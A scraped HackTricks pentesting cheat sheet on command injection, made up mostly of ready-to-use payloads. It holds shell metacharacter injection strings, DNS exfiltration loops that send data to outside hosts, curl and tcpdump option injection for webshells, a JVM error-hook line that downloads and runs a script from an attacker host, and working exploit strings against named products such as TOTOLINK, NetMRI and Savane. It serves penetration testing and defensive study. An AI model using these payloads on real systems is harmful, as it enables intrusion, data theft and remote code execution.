# HackTricks - Command Injection
Source: https://hacktricks.wiki/en/pentesting-web/command-injection.html
Scraped: 2026-11-29 (distilled; strong on modern 2024-2026 real-world patterns)

## Core payloads (terminate quoted context first if inside quotes)
```
ls||id  ls|id  ls&&id  ls&id  ls %0A id   # %0A newline RECOMMENDED
ls%0abash%09-c%09"id"%0a    # newline + tab
`ls`  $(ls)  ls; id  ls${LS_COLORS:10:1}${IFS}id
> /var/www/html/out.txt   # redirect output to webroot
< /etc/passwd             # feed input
```
Top-25 likely RCE params: cmd, exec, command, execute, ping, query, jump, code, reg, do, func, arg, option, load, process, step, read, function, req, feature, exe, module, payload, run, print.

## Blind extraction
- Time char-by-char: `time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi`.
- DNS: `for i in $(ls /) ; do host "$i.<sub>.d.zhack.ca"; done`; `$(host $(wget -h|head -n1|sed 's/[ ,]/-/g'|tr -d '.').sudo.co.il)`. Tools: dnsbin.zhack.ca, pingb.in, interactsh.

## Node.js child_process (JS/TS backends)
VULN: `exec(\`/usr/bin/do-something --id_user ${id_user} ...\`)` - exec() spawns `/bin/sh -c` so `;`/backtick/`&&`/`|`/`$()` inject. PHP `proc_open()` with a string (not array) = same. FIX: `execFile('/usr/bin/x', ['--id_user', id_user, ...])` or spawn() without shell - each arg a separate array element, no shell. Real: Synology Photos <=1.7.0-0794 unauth WebSocket -> id_user into exec() -> RCE (Pwn2Own Ireland 2024).

## Argument / option injection (NO shell metacharacters needed)
Even with execve/execFile and no shell, many programs parse any arg starting with `-`/`--` as an OPTION. Surfaces: embedded web UIs/CGI building `ping <user>`/`tcpdump -i <iface> -w <file>`/`curl <url>`; centralized CGI routers (`/cgi-bin/x.cgi?topicurl=<handler>`); admin wrappers passing user filenames/options to privileged utils.
What to try (value starts with `-`/`--`):
- ping: `-f` / `-c 100000` (DoS).
- curl: `-o /tmp/x` (write arbitrary path -> webshell), `-K <url>` (load attacker config).
- tcpdump: `-G 1 -W 1 -z /path/script.sh` (post-rotate execution in unsafe wrappers).
- Try to bypass naive `--` mitigations prepended in the wrong place.
Generic CGI PoC: `topicurl=<handler>&param=-n`; unauth RCE when a handler concatenates into a shell: `topicurl=setEasyMeshAgentCfg&agentName=;id;` (TOTOLINK). Ref Unit42 TOTOLINK X6000R.

## ExifTool option injection via newline (line-oriented protocol)
Gotenberg PDF metadata writer: untrusted JSON keys -> ExifTool tag assignments; a NEWLINE in a key creates another argument line (bypasses exact-match tag filtering); ExifTool `-if` then evaluates a Perl expression -> RCE. Trust boundary = metadata->ExifTool serialization, not shell/PDF. (Filtering leading hyphens / exact key names is insufficient against line-delimited arg smuggling.)

## JVM argument injection -> RCE (no bytecode, no shell metachars)
Any primitive injecting JVM args (`_JAVA_OPTIONS`, launcher config, `AdditionalJavaArguments`): force a crash (`-XX:MaxMetaspaceSize=16m` or tiny `-Xmx`) + error hook (`-XX:OnOutOfMemoryError="<cmd>"` / `-XX:OnError="<cmd>"`), optionally `-XX:+CrashOnOutOfMemoryError`. e.g. `-XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="/bin/sh -c 'curl https://attacker/p.sh|sh'"`. Runs at launcher integrity level.

## Executable-selection flaw (path built from untrusted connector name)
PaperCut Scan to Fax: `getAbsoluteBinaryPath(providerConnector)` appends untrusted name to a trusted dir, accepts if `Files.isExecutable` (or `.exe` retry) - no containment check. Traversing `faxProviderModel=..\..\..\Windows\System32\cmd` + configurable arg template `/c whoami` -> runs cmd.exe. Argument array (no shell) but the configurable arg template makes it useful.

## Second-order / stored (real cases)
- Savane: register/change email to `` a`touch${IFS}/tmp/savane-rce-proof`@attacker.example `` (validator accepts metacharacters in local part, rejects literal spaces); later "Test GPG keys" at `/my/admin/change.php?item=gpgkey` consumes the stored address via `proc_open()` string -> backtick runs before GPG, `${IFS}` supplies whitespace.
- Log-poisoning -> later shell sink: NetScaler Perl monitor `grep|tail|sed|awk` over logs builds `$WR_PPE_COREFILE_NAME` then interpolates into a backtick `find`; first pipeline treats metachars as data, second gives them shell meaning. An immediate HTTP response is NOT proof - trace unauthenticated log writer -> scheduled reader -> later shell sink. Similar: Zimbra SMTP log poisoning, incron, Logstash file input.
- Cert PEM preamble (RFC 7468 allows text before BEGIN): `OpenSSL::X509::Certificate.new` accepts `$(...)` preamble, later `execSync('echo "${cert}" | openssl x509')` runs it (double quotes don't stop command substitution). Field that SURVIVES parsing matters (raw intermediate stored unnormalized). STAR Labs Cisco SSM.

## File-upload -> converter sink
Trace the SAVED FILENAME into the command builder, not just content. `addslashes()` on the name + escaping literal spaces does NOT neutralize shell metachars before the path is appended. Native `.odt` bypassed conversion but other accepted formats reached the shell-backed converter - check which extensions actually reach the sink (SPIP odt2spip).

## Other
- runkit PHP: admin "rule engine" evaluating attacker PHP + runkit extension -> `runkit_function_redefine` -> persistent RCE.
- Bash arithmetic re-tokenization: RewriteMap helpers comparing in `[[ $a -gt $b ]]` / `$((...))` re-expand attacker-controlled variable/array names (Ivanti EPMM `h=gPath['sleep 5']` -> runs during arithmetic check; bypasses metacharacter filters).
- NetMRI numeric-prefix check: `saml_id` only had to START with an integer before `IO.popen`: `/webui/application/get_saml_request?saml_id=1%26http://$(whoami)`.
- Windows wildcard: `powershell C:**2\n??e*d.*?` (notepad); `@^p^o^w^e^r^shell c:**32\c*?c.e?e` (calc).
- If input is eval'd as JS (eval/new Function/vm) not shell -> Server-Side JavaScript Injection (different class).
